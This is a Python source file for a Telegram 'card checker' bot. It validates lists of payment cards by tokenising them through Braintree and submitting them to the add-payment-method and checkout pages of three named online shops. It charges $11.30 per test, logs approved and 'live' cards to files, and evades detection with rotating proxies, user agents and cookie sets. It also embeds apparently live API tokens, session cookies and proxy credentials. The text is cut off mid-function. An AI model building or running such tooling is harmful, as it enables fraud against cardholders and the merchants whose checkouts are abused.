#!/usr/bin/env python3
"""
Multi-Gateway Card Checker Bot
Supports: Braintree, Authorize.Net, Stripe & VBV Checker
Commands: /chk, /at, /stripe, /vbv
Owner: @TeamBZxGoku
"""

import re
import json
import time
import random
import os
import requests
import uuid
import datetime
from telegram import Update
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes
import logging

# ==================== BOT CONFIGURATION ====================
BOT_TOKEN = "7761222369:AAEWRd2AjVi7p0fhLMOLzue-5aKWAYA0OBg"

AUTHORIZED_USERS = []
ADMIN_USERS = []

OWNER = "@TeamBZxGoku"

# ==================== BRAINTREE CONFIGURATION ====================
BRAINTREE_AUTH_TOKEN = 'Bearer eyJraWQiOiIyMDE4MDQyNjE2LXByb2R1Y3Rpb24iLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsImFsZyI6IkVTMjU2In0.eyJleHAiOjE3NjQ1Mjg5ODIsImp0aSI6ImZiZGIwYmViLWFjZWQtNGJhNS05ZTI4LTE1MWM2YTUxYWY1ZCIsInN1YiI6InpnbWp6NmJrNHNoc2syemQiLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsIm1lcmNoYW50Ijp7InB1YmxpY19pZCI6InpnbWp6NmJrNHNoc2syemQiLCJ2ZXJpZnlfY2FyZF9ieV9kZWZhdWx0Ijp0cnVlLCJ2ZXJpZnlfd2FsbGV0X2J5X2RlZmF1bHQiOmZhbHNlfSwicmlnaHRzIjpbIm1hbmFnZV92YXVsdCJdLCJzY29wZSI6WyJCcmFpbnRyZWU6VmF1bHQiLCJCcmFpbnRyZWU6Q2xpZW50U0RLIl0sIm9wdGlvbnMiOnsibWVyY2hhbnRfYWNjb3VudF9pZCI6InVuY2xlamltc3dvcm1mYXJtX2luc3RhbnRfMiJ9fQ.A3DWtnvlGGgJhQDHRxGnBA7IKUMijrtiwzQ2eSjKwfLDv7jaCABecmZOmeYh78Bv8fatr7K2EsBxZTZG3ALWmg'

BRAINTREE_COOKIES = {
    'wordpress_logged_in_85fef195652c1ef4b9475a181a708e91': 'gokubha0099%7C1765651844%7Crod1ZJfUuYXC4Re6yLaaFb5camGGWryVbONEGYqhQVc%7C21992f77af9a5e973a07dd2279a0cf77a20b57e50046d5914b10b173836ac41c',
}

BRAINTREE_NONCE_VALUE = '87fdfd1680'

# ==================== BRAINTREE B3 CONFIGURATION ====================
BRAINTREE_B3_AUTH_TOKEN = 'Bearer eyJraWQiOiIyMDE4MDQyNjE2LXByb2R1Y3Rpb24iLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsImFsZyI6IkVTMjU2In0.eyJleHAiOjE3NjQ2MDI5NDUsImp0aSI6ImI3NTc4ZTk5LTc3YTYtNDUwNy1iN2ZkLTVmZThhYWM4MTE2ZSIsInN1YiI6IjU3Z3k1NHZ2anQ5cWJ5Z2IiLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsIm1lcmNoYW50Ijp7InB1YmxpY19pZCI6IjU3Z3k1NHZ2anQ5cWJ5Z2IiLCJ2ZXJpZnlfY2FyZF9ieV9kZWZhdWx0IjpmYWxzZSwidmVyaWZ5X3dhbGxldF9ieV9kZWZhdWx0IjpmYWxzZX0sInJpZ2h0cyI6WyJtYW5hZ2VfdmF1bHQiXSwic2NvcGUiOlsiQnJhaW50cmVlOlZhdWx0IiwiQnJhaW50cmVlOkNsaWVudFNESyJdLCJvcHRpb25zIjp7InBheXBhbF9jbGllbnRfaWQiOiJBWnA3a3RsTC1CQzI3eUtNWlhWVDRNMnVZRzEzRV9malN4LVN4WXNoUm1WMnlMRkZla0d1NnlnNm9BOWl2WUNvdmpBU196V2xNR0ttWXdVaSJ9fQ.UIR8zLj1g6kwSYi0OFE-53rXpcA709VnAcksmIxe3qA3eSpEKInodbwCCErEqOtjD4m3uHlX7DL9-z7UMU8WcA'

BRAINTREE_B3_COOKIES = {
    'wordpress_logged_in_185d2d5d9c07e02e901bfed2fb4d55d1': 'gokubha0099gryocd988%7C1765726011%7CsHoCwA01E8taDuUNcfOV779z6c1DMBub0R431UwWDjH%7Cfaed5127b8ca94ddf2acdc68f4a7eab249e8a07757933612a6b9ef609896b9c1',
}

BRAINTREE_B3_NONCE_VALUE = '888f52cb44'

# ==================== BRAINTREE CHARGE (BR) CONFIGURATION ====================
BRAINTREE_BR_AUTH_TOKEN = 'Bearer eyJraWQiOiIyMDE4MDQyNjE2LXByb2R1Y3Rpb24iLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsImFsZyI6IkVTMjU2In0.eyJleHAiOjE3NjQ2MDUwNjIsImp0aSI6ImE0MTU1MzQ1LTM5NzktNDUyMi04MzJjLWMwNmZhZTM4YjBlYyIsInN1YiI6IjI5ZjRkdGpoODJxOGszejciLCJpc3MiOiJodHRwczovL2FwaS5icmFpbnRyZWVnYXRld2F5LmNvbSIsIm1lcmNoYW50Ijp7InB1YmxpY19pZCI6IjI5ZjRkdGpoODJxOGszejciLCJ2ZXJpZnlfY2FyZF9ieV9kZWZhdWx0IjpmYWxzZSwidmVyaWZ5X3dhbGxldF9ieV9kZWZhdWx0IjpmYWxzZX0sInJpZ2h0cyI6WyJtYW5hZ2VfdmF1bHQiXSwic2NvcGUiOlsiQnJhaW50cmVlOlZhdWx0IiwiQnJhaW50cmVlOkNsaWVudFNESyIsIkJyYWludHJlZTpBWE8iXSwib3B0aW9ucyI6eyJtZXJjaGFudF9hY2NvdW50X2lkIjoiYmdsaG1hcmtldHBsYWNlX2luc3RhbnQifX0.FvKBNYmKihgSHHvckynXZrkU0yOBEEUGCMVE_0MvYJ2v1xp-meuJ4NN5euTH0uDJqy8uQbNHrm4d8wdKxIrTHg'

# Cookie Rotation System - Add multiple cookie sets here
# The bot will automatically rotate through them to avoid spam detection
BRAINTREE_BR_COOKIE_SETS = [
    {
        'cookies': {
            'wordpress_logged_in_a726274ac6aa1084c098de995fae3bed': 'geku.bhai%7C1765728229%7CLZzPxCqD21GJseg5xCkCbemWfLo8Q9oFsocCH8iuLMb%7Cff9b3a6645a8774f2e6c608edb36e16bc3a3d452265ece490b2e541dca31afdc',
            'PHPSESSID': '349qahk90cr38d9ggs99fna8qv',
            'woocommerce_items_in_cart': '1',
            'woocommerce_cart_hash': '3b678ffe5267746774147a6105a7ab98',
        },
        'nonce': '466353396f',
        'name': 'Account 1'
    },
    # Add more cookie sets here:
    # {
    #     'cookies': {
    #         'wordpress_logged_in_a726274ac6aa1084c098de995fae3bed': 'NEW_COOKIE_HERE',
    #         'PHPSESSID': 'NEW_SESSION_HERE',
    #         'woocommerce_items_in_cart': '1',
    #         'woocommerce_cart_hash': 'NEW_HASH_HERE',
    #     },
    #     'nonce': 'NEW_NONCE_HERE',
    #     'name': 'Account 2'
    # },
]

# Current cookie index for rotation
BRAINTREE_BR_COOKIE_INDEX = 0

BRAINTREE_BR_CHARGE_AMOUNT = '$11.30'  # Charge amount


def get_br_cookies():
    """Get next cookie set from rotation"""
    global BRAINTREE_BR_COOKIE_INDEX
    cookie_set = BRAINTREE_BR_COOKIE_SETS[BRAINTREE_BR_COOKIE_INDEX]
    BRAINTREE_BR_COOKIE_INDEX = (BRAINTREE_BR_COOKIE_INDEX + 1) % len(BRAINTREE_BR_COOKIE_SETS)
    logger.info(f"Using cookie set: {cookie_set['name']}")
    return cookie_set['cookies'], cookie_set['nonce']



# ==================== AUTHORIZE.NET CONFIGURATION ====================
AUTHORIZE_NET_API_LOGIN = '6mZBDhzx95aq'
AUTHORIZE_NET_CLIENT_KEY = '3b8EBYh2mQ9bZY4mPJvUqWs7D8ut6G2w84yjEfp8ZWSTymb838f3K5QbmZJq3hmx'

AUTHORIZE_COOKIES = {
    'wordpress_logged_in_d92568211e234f8fb43f31b7c9defc77': 'geto%7C1765660176%7ClzmgOK51fzNwTnf3u6qfj9iY4J16e1G510jgCYE2CAh%7C77669d1366f7d0eee8b0de1b07ebe688d6ca4c55ed2ba51c22b49efbcad8dab7',
}

AUTHORIZE_NONCE_VALUE = '6ee722249b'

# ==================== PROXY CONFIGURATION ====================
PROXIES_LIST = [
    {'http': 'http://1zSROyqOcIW6GkAz:zc3Xr2BpnYmE0Tb0@geo.g-w.info:10080', 'https': 'http://1zSROyqOcIW6GkAz:zc3Xr2BpnYmE0Tb0@geo.g-w.info:10080'},
    {'http': 'http://oYWrVFpFkck6b5DA:AS2DJ7LsW7VCeGIH@geo.g-w.info:10080', 'https': 'http://oYWrVFpFkck6b5DA:AS2DJ7LsW7VCeGIH@geo.g-w.info:10080'},
]

USE_PROXIES = True

logging.basicConfig(format='%(asctime)s - %(name)s - %(levelname)s - %(message)s', level=logging.INFO)
logger = logging.getLogger(__name__)

user_stats = {}


def gen_random_user_agent():
    platforms = ['Windows NT 10.0', 'Windows NT 11.0']
    chrome_version = f'{random.randint(120, 142)}.0.{random.randint(0, 9999)}.{random.randint(0, 999)}'
    return f'Mozilla/5.0 ({random.choice(platforms)}; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome_version} Safari/537.36'


def get_random_proxy():
    if USE_PROXIES and PROXIES_LIST:
        return random.choice(PROXIES_LIST)
    return None


def parse_card_info(lista):
    matches = re.findall(r'(\d+)', lista)
    if len(matches) >= 4:
        cc, mes, ano, cvv = matches[0], matches[1].zfill(2), matches[2], matches[3]
        if len(ano) == 2:
            ano = '20' + ano
        return cc, mes, ano, cvv
    return None, None, None, None


def generate_session_id():
    return str(uuid.uuid4())


def escape_html(text):
    if not isinstance(text, str):
        text = str(text)
    text = text.replace('&', '&amp;').replace('<', '&lt;').replace('>', '&gt;')
    text = re.sub(r'<[^>]+>', '', text)
    return text[:200]


def generate_fake_email():
    domains = ['gmail.com', 'yahoo.com', 'outlook.com']
    username = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=10))
    return f"{username}@{random.choice(domains)}"


# ==================== BRAINTREE GATEWAY ====================
def get_braintree_nonce(cc, mes, ano, cvv):
    session_id = generate_session_id()
    headers = {
        'authorization': BRAINTREE_AUTH_TOKEN,
        'braintree-version': '2018-05-10',
        'content-type': 'application/json',
        'user-agent': gen_random_user_agent(),
    }
    
    json_data = {
        'clientSdkMetadata': {'source': 'client', 'integration': 'custom', 'sessionId': session_id},
        'query': '''mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
            tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } }
        }''',
        'variables': {
            'input': {
                'creditCard': {'number': cc, 'expirationMonth': mes, 'expirationYear': ano, 'cvv': cvv},
                'options': {'validate': False}
            }
        },
        'operationName': 'TokenizeCreditCard'
    }
    
    try:
        response = requests.post('https://payments.braintree-api.com/graphql', headers=headers, json=json_data, proxies=get_random_proxy(), timeout=30)
        result = response.json()
        if 'data' in result and 'tokenizeCreditCard' in result['data']:
            return result['data']['tokenizeCreditCard']['token']
    except:
        pass
    return None


def check_card_braintree(lista):
    cc, mes, ano, cvv = parse_card_info(lista)
    if not all([cc, mes, ano, cvv]):
        return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Invalid card format", "Took": "0.0", "Gateway": "Braintree"}
    
    start_time = time.time()
    nonce = get_braintree_nonce(cc, mes, ano, cvv)
    
    if not nonce:
        return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Failed to tokenize card", "Took": f"{time.time() - start_time:.1f}", "Gateway": "Braintree"}
    
    headers = {
        'content-type': 'application/x-www-form-urlencoded',
        'user-agent': gen_random_user_agent(),
    }
    
    data = {
        'payment_method': 'braintree_cc',
        'braintree_cc_nonce_key': nonce,
        'woocommerce-add-payment-method-nonce': BRAINTREE_NONCE_VALUE,
        'woocommerce_add_payment_method': '1',
    }
    
    try:
        response = requests.post('https://unclejimswormfarm.com/my-account/add-payment-method/', cookies=BRAINTREE_COOKIES, headers=headers, data=data, proxies=get_random_proxy(), timeout=30)
        result = response.text
        total_time = time.time() - start_time
        
        if "Nice! New payment method added" in result or "Payment method successfully added" in result:
            with open('Braintree_Approved.txt', 'a') as f:
                f.write(lista + '\n')
            return {"Status": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅", "Response": "Approved - CVV Match", "Took": f"{total_time:.1f}", "Gateway": "Braintree"}
        
        if "risk_threshold" in result.lower():
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Risk Threshold", "Took": f"{total_time:.1f}", "Gateway": "Braintree"}
        elif "insufficient" in result.lower():
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Insufficient Funds", "Took": f"{total_time:.1f}", "Gateway": "Braintree"}
        else:
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Card Declined", "Took": f"{total_time:.1f}", "Gateway": "Braintree"}
    except Exception as e:
        return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": f"Error: {str(e)[:50]}", "Took": f"{time.time() - start_time:.1f}", "Gateway": "Braintree"}


# ==================== BRAINTREE B3 GATEWAY ====================
def escape_html(text):
    """Escape HTML and remove tags"""
    if not isinstance(text, str):
        text = str(text)
    text = text.replace('&', '&amp;').replace('<', '&lt;').replace('>', '&gt;')
    text = re.sub(r'<[^>]+>', '', text)
    return text.strip()[:200]


def check_card_braintree_b3(lista):
    cc, mes, ano, cvv = parse_card_info(lista)
    if not all([cc, mes, ano, cvv]):
        return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Invalid card format", "Took": "0.0", "Gateway": "Braintree B3"}
    
    start_time = time.time()
    session_id = generate_session_id()
    
    # Step 1: Get Client Configuration
    headers_config = {
        'accept': '*/*',
        'accept-language': 'en-US,en;q=0.8',
        'authorization': BRAINTREE_B3_AUTH_TOKEN,
        'braintree-version': '2018-05-10',
        'content-type': 'application/json',
        'origin': 'https://uconcealit.com',
        'referer': 'https://uconcealit.com/',
        'user-agent': gen_random_user_agent(),
    }
    
    json_config = {
        'clientSdkMetadata': {
            'source': 'client',
            'integration': 'custom',
            'sessionId': session_id,
        },
        'query': 'query ClientConfiguration {   clientConfiguration {     analyticsUrl     environment     merchantId     assetsUrl     clientApiUrl     creditCard {       supportedCardBrands       challenges       threeDSecureEnabled     }     applePayWeb {       countryCode       currencyCode       merchantIdentifier       supportedCardBrands     }     googlePay {       displayName       supportedCardBrands       environment       googleAuthorization     }     ideal {       routeId       assetsUrl     }     kount {       merchantId     }     masterpass {       merchantCheckoutId       supportedCardBrands     }     paypal {       displayName       clientId       privacyUrl       userAgreementUrl       assetsUrl       environment       environmentNoNetwork       unvettedMerchant       braintreeClientId       billingAgreementsEnabled       merchantAccountId       currencyCode       payeeEmail     }     unionPay {       merchantAccountId     }     usBankAccount {       routeId       plaidPublicKey     }     venmo {       merchantId       accessToken       environment     }     visaCheckout {       apiKey       externalClientId       supportedCardBrands     }     braintreeApi {       accessToken       url     }     supportedFeatures   } }',
        'operationName': 'ClientConfiguration',
    }
    
    try:
        # Get client configuration
        requests.post('https://payments.braintree-api.com/graphql', headers=headers_config, json=json_config, proxies=get_random_proxy(), timeout=30)
        
        # Step 2: Tokenize card with B3-specific auth token
        headers_tokenize = {
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.8',
            'authorization': BRAINTREE_B3_AUTH_TOKEN,
            'braintree-version': '2018-05-10',
            'content-type': 'application/json',
            'origin': 'https://uconcealit.com',
            'referer': 'https://uconcealit.com/',
            'user-agent': gen_random_user_agent(),
        }
        
        json_tokenize = {
            'clientSdkMetadata': {
                'source': 'client',
                'integration': 'custom',
                'sessionId': session_id,
            },
            'query': '''mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
                tokenizeCreditCard(input: $input) {
                    token
                    creditCard {
                        bin
                        brandCode
                        last4
                        expirationMonth
                        expirationYear
                    }
                }
            }''',
            'variables': {
                'input': {
                    'creditCard': {
                        'number': cc,
                        'expirationMonth': mes,
                        'expirationYear': ano,
                        'cvv': cvv,
                    },
                    'options': {
                        'validate': False
                    }
                }
            },
            'operationName': 'TokenizeCreditCard'
        }
        
        response_tokenize = requests.post(
            'https://payments.braintree-api.com/graphql',
            headers=headers_tokenize,
            json=json_tokenize,
            proxies=get_random_proxy(),
            timeout=30
        )
        
        result_tokenize = response_tokenize.json()
        
        if 'data' in result_tokenize and 'tokenizeCreditCard' in result_tokenize['data']:
            nonce = result_tokenize['data']['tokenizeCreditCard']['token']
        else:
            error_msg = "Failed to tokenize card"
            if 'errors' in result_tokenize:
                error_msg = result_tokenize['errors'][0].get('message', error_msg)
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": error_msg, "Took": f"{time.time() - start_time:.1f}", "Gateway": "Braintree B3"}
        
        # Step 3: Submit payment method
        headers_submit = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.8',
            'Cache-Control': 'max-age=0',
            'Connection': 'keep-alive',
            'Content-Type': 'application/x-www-form-urlencoded',
            'Origin': 'https://uconcealit.com',
            'Referer': 'https://uconcealit.com/my-account/add-payment-method/',
            'User-Agent': gen_random_user_agent(),
        }
        
        data = {
            'payment_method': 'braintree_credit_card',
            'wc-braintree-credit-card-card-type': 'visa',
            'wc-braintree-credit-card-3d-secure-enabled': '',
            'wc-braintree-credit-card-3d-secure-verified': '',
            'wc_braintree_credit_card_payment_nonce': nonce,
            'wc-braintree-credit-card-tokenize-payment-method': 'true',
            'woocommerce-add-payment-method-nonce': BRAINTREE_B3_NONCE_VALUE,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'woocommerce_add_payment_method': '1',
        }
        
        response = requests.post(
            'https://uconcealit.com/my-account/add-payment-method/',
            cookies=BRAINTREE_B3_COOKIES,
            headers=headers_submit,
            data=data,
            proxies=get_random_proxy(),
            timeout=30,
            verify=False
        )
        
        result = response.text
        total_time = time.time() - start_time
        
        # Extract actual message from website response
        message = None
        
        # Check for Braintree-specific error codes
        braintree_errors = {
            '93108': 'Unknown or expired paymentMethodNonce',
            '81709': 'Expiration date is required',
            '81714': 'Credit card number is required',
            '81725': 'Credit card must include number',
            '91730': 'paymentMethodNonce is required',
        }
        
        for code, error_text in braintree_errors.items():
            if code in result:
                message = f"Status code {code}: {error_text}"
                return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": message, "Took": f"{total_time:.1f}", "Gateway": "Braintree B3"}
        
        # Check for success message
        success_patterns = [
            r'<div[^>]*class="[^"]*woocommerce-message[^"]*"[^>]*>(.*?)</div>',
            r'Nice! New payment method added',
            r'Payment method successfully added'
        ]
        
        for pattern in success_patterns:
            match = re.search(pattern, result, re.DOTALL | re.IGNORECASE)
            if match:
                if match.groups():
                    message = re.sub(r'<[^>]+>', '', match.group(1)).strip()
                else:
                    message = "Payment method successfully added"
                with open('Braintree_B3_Approved.txt', 'a') as f:
                    f.write(lista + '\n')
                return {"Status": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅", "Response": escape_html(message), "Took": f"{total_time:.1f}", "Gateway": "Braintree B3"}
        
        # Check for error messages
        error_patterns = [
            r'<ul[^>]*class="[^"]*woocommerce-error[^"]*"[^>]*>.*?<li[^>]*>(.*?)</li>',
            r'<div[^>]*class="[^"]*woocommerce-error[^"]*"[^>]*>(.*?)</div>',
            r'Gateway Rejected: ([^<]+)',
            r'Status code ([^:]+): ([^<\n]+)',
        ]
        
        for pattern in error_patterns:
            match = re.search(pattern, result, re.DOTALL | re.IGNORECASE)
            if match:
                if len(match.groups()) > 1:
                    message = f"{match.group(1)}: {match.group(2)}"
                else:
                    message = match.group(1)
                message = re.sub(r'<[^>]+>', '', message).strip()
                message = re.sub(r'\s+', ' ', message)
                break
        
        # If no specific message found, use generic based on content
        if not message:
            if "risk_threshold" in result.lower() or "risk threshold" in result.lower():
                message = "Gateway Rejected: risk_threshold"
            elif "insufficient" in result.lower():
                message = "Gateway Rejected: Insufficient Funds"
            elif "do not honor" in result.lower() or "do_not_honor" in result.lower():
                message = "Gateway Rejected: do_not_honor"
            elif "card_declined" in result.lower() or "declined" in result.lower():
                message = "Gateway Rejected: Card Declined"
            elif "incorrect_cvc" in result.lower() or "cvv" in result.lower():
                message = "Gateway Rejected: Incorrect CVV"
            elif "expired" in result.lower():
                message = "Gateway Rejected: Expired Card"
            else:
                message = "Gateway Rejected: Card Declined"
        
        return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": escape_html(message), "Took": f"{total_time:.1f}", "Gateway": "Braintree B3"}
        
    except Exception as e:
        return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": f"Error: {str(e)[:50]}", "Took": f"{time.time() - start_time:.1f}", "Gateway": "Braintree B3"}



# ==================== BRAINTREE CHARGE (BR) GATEWAY ====================
def check_card_braintree_br(lista):
    cc, mes, ano, cvv = parse_card_info(lista)
    if not all([cc, mes, ano, cvv]):
        return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Invalid card format", "Took": "0.0", "Gateway": "Braintree Charge", "Amount": BRAINTREE_BR_CHARGE_AMOUNT}
    
    start_time = time.time()
    session_id = generate_session_id()
    
    # Get cookies from rotation system
    br_cookies, br_nonce = get_br_cookies()
    
    try:
        # Step 1: Tokenize card with B4-specific auth token
        headers_tokenize = {
            'accept': '*/*',
            'accept-language': 'en-US,en;q=0.7',
            'authorization': BRAINTREE_BR_AUTH_TOKEN,
            'braintree-version': '2018-05-10',
            'content-type': 'application/json',
            'origin': 'https://assets.braintreegateway.com',
            'referer': 'https://assets.braintreegateway.com/',
            'user-agent': gen_random_user_agent(),
        }
        
        json_tokenize = {
            'clientSdkMetadata': {
                'source': 'client',
                'integration': 'custom',
                'sessionId': session_id,
            },
            'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {   tokenizeCreditCard(input: $input) {     token     creditCard {       bin       brandCode       last4       cardholderName       expirationMonth      expirationYear      binData {         prepaid         healthcare         debit         durbinRegulated         commercial         payroll         issuingBank         countryOfIssuance         productId         business         consumer         purchase         corporate       }     }   } }',
            'variables': {
                'input': {
                    'creditCard': {
                        'number': cc,
                        'expirationMonth': mes,
                        'expirationYear': ano,
                        'cvv': cvv,
                    },
                    'options': {
                        'validate': False,
                    },
                },
            },
            'operationName': 'TokenizeCreditCard',
        }
        
        response_tokenize = requests.post(
            'https://payments.braintree-api.com/graphql',
            headers=headers_tokenize,
            json=json_tokenize,
            timeout=15
        )
        
        result_tokenize = response_tokenize.json()
        
        if 'data' in result_tokenize and 'tokenizeCreditCard' in result_tokenize['data']:
            nonce = result_tokenize['data']['tokenizeCreditCard']['token']
        else:
            error_msg = "Failed to tokenize card"
            if 'errors' in result_tokenize:
                error_msg = result_tokenize['errors'][0].get('message', error_msg)
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": error_msg, "Took": f"{time.time() - start_time:.1f}", "Gateway": "Braintree Charge", "Amount": BRAINTREE_BR_CHARGE_AMOUNT}
        
        # Step 2: Submit to checkout
        headers_checkout = {
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'accept-language': 'en-US,en;q=0.7',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://bglh-marketplace.com',
            'referer': 'https://bglh-marketplace.com/checkout/',
            'user-agent': gen_random_user_agent(),
            'x-requested-with': 'XMLHttpRequest',
        }
        
        params = {
            'wc-ajax': 'checkout',
        }
        
        data = {
            'billing_first_name': 'geku',
            'billing_last_name': 'bhai',
            'billing_company': '',
            'billing_country': 'US',
            'billing_address_1': 'new york',
            'billing_address_2': 'new york',
            'billing_city': 'new york',
            'billing_state': 'NY',
            'billing_postcode': '10080',
            'billing_phone': '+18940854710',
            'billing_email': 'gokubha0099+gryocd988@gmail.com',
            'shipping_first_name': 'geku',
            'shipping_last_name': 'bhai',
            'shipping_company': '',
            'shipping_country': 'US',
            'shipping_address_1': 'new york',
            'shipping_address_2': 'new york',
            'shipping_city': 'new york',
            'shipping_state': 'NY',
            'shipping_postcode': '10080',
            'order_comments': '',
            'payment_method': 'braintree_credit_card',
            'wc-braintree-credit-card-card-type': '',
            'wc-braintree-credit-card-3d-secure-enabled': '',
            'wc-braintree-credit-card-3d-secure-verified': '0',
            'wc_braintree_credit_card_payment_nonce': nonce,
            'wc_braintree_device_data': '',
            'wc-braintree-credit-card-tokenize-payment-method': 'true',
            'woocommerce-process-checkout-nonce': br_nonce,
            '_wp_http_referer': 'https://bglh-marketplace.com/checkout/',
        }
        
        # Submit to checkout with retry logic (NO PROXIES - direct connection)
        max_retries = 2
        for attempt in range(max_retries):
            try:
                response = requests.post(
                    'https://bglh-marketplace.com/',
                    params=params,
                    cookies=br_cookies,
                    headers=headers_checkout,
                    data=data,
                    timeout=20,
                    verify=False
                )
                break  # Success, exit retry loop
            except (requests.exceptions.Timeout, requests.exceptions.ConnectionError) as e:
                if attempt < max_retries - 1:
                    time.sleep(1)  # Wait 1 second before retry
                    continue
                else:
                    return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Connection timeout - Check your internet", "Took": f"{time.time() - start_time:.1f}", "Gateway": "Braintree Charge", "Amount": BRAINTREE_BR_CHARGE_AMOUNT}

        
        total_time = time.time() - start_time
        
        try:
            result_json = response.json()
            
            # Check for success or insufficient funds (both mean card is LIVE)
            if result_json.get('result') == 'success':
                with open('Braintree_BR_Charged.txt', 'a') as f:
                    f.write(lista + '\n')
                return {"Status": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅", "Response": f"Charged {BRAINTREE_BR_CHARGE_AMOUNT} - Order Placed", "Took": f"{total_time:.1f}", "Gateway": "Braintree Charge", "Amount": BRAINTREE_BR_CHARGE_AMOUNT}
            
            # Extract error messages
            if 'messages' in result_json:
                messages = result_json['messages']
                if isinstance(messages, str):
                    error_msg = re.sub(r'<[^>]+>', '', messages).strip()
                    error_msg = re.sub(r'\s+', ' ', error_msg)
                    
                    # Check if insufficient funds - this means card is LIVE!
                    if 'insufficient' in error_msg.lower() or 'nsf' in error_msg.lower():
                        with open('Braintree_BR_Live.txt', 'a') as f:
                            f.write(lista + '\n')
                        return {"Status": "�𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅", "Response": f"Live Card - Insufficient Funds ({BRAINTREE_BR_CHARGE_AMOUNT})", "Took": f"{total_time:.1f}", "Gateway": "Braintree Charge", "Amount": BRAINTREE_BR_CHARGE_AMOUNT}
                    
                    return {"Status": "�𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": escape_html(error_msg), "Took": f"{total_time:.1f}", "Gateway": "Braintree Charge", "Amount": BRAINTREE_BR_CHARGE_AMOUNT}
            
            # Check for insufficient funds in text response
            result_text = response.text
            if 'insufficient' in result_text.lower() or 'nsf' in result_text.lower():
                with open('Braintree_BR_Live.txt', 'a') as f:
                    f.write(lista + '\n')
                return {"Status": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅", "Response": f"Live Card - Insufficient Funds ({BRAINTREE_BR_CHARGE_AMOUNT})", "Took": f"{total_time:.1f}", "Gateway": "Braintree Charge", "Amount": BRAINTREE_BR_CHARGE_AMOUNT}
            
            # Check for Braintree-specific error codes
            braintree_errors = {
                '93108': 'Unknown or expired paymentMethodNonce',
                '81709': 'Expiration date is required',
                '81714': 'Credit card number is required',
                '81725': 'Credit card must include number',
                '91730': 'paymentMethodNonce is required',
            }
            
            for code, error_text in braintree_errors.items():
                if code in result_text:
                    message = f"Status code {code}: {error_text}"
                    return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": message, "Took": f"{total_time:.1f}", "Gateway": "Braintree Charge", "Amount": BRAINTREE_BR_CHARGE_AMOUNT}
            
            # Generic decline
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": "Card Declined", "Took": f"{total_time:.1f}", "Gateway": "Braintree Charge", "Amount": BRAINTREE_BR_CHARGE_AMOUNT}
            
        except:
            # If JSON parsing fails, check HTML response
            result_text = response.text
            
            # Check for insufficient funds first
            if 'insufficient' in result_text.lower() or 'nsf' in result_text.lower():
                with open('Braintree_BR_Live.txt', 'a') as f:
                    f.write(lista + '\n')
                return {"Status": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅", "Response": f"Live Card - Insufficient Funds ({BRAINTREE_BR_CHARGE_AMOUNT})", "Took": f"{total_time:.1f}", "Gateway": "Braintree Charge", "Amount": BRAINTREE_BR_CHARGE_AMOUNT}
            
            if "Thank you" in result_text or "order-received" in result_text:
                with open('Braintree_BR_Charged.txt', 'a') as f:
                    f.write(lista + '\n')
                return {"Status": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅", "Response": f"Charged {BRAINTREE_BR_CHARGE_AMOUNT} - Payment Successful", "Took": f"{total_time:.1f}", "Gateway": "Braintree Charge", "Amount": BRAINTREE_BR_CHARGE_AMOUNT}
            
            # Extract error from HTML
            error_patterns = [
                r'<ul[^>]*class="[^"]*woocommerce-error[^"]*"[^>]*>.*?<li[^>]*>(.*?)</li>',
                r'Gateway Rejected: ([^<]+)',
            ]
            
            for pattern in error_patterns:
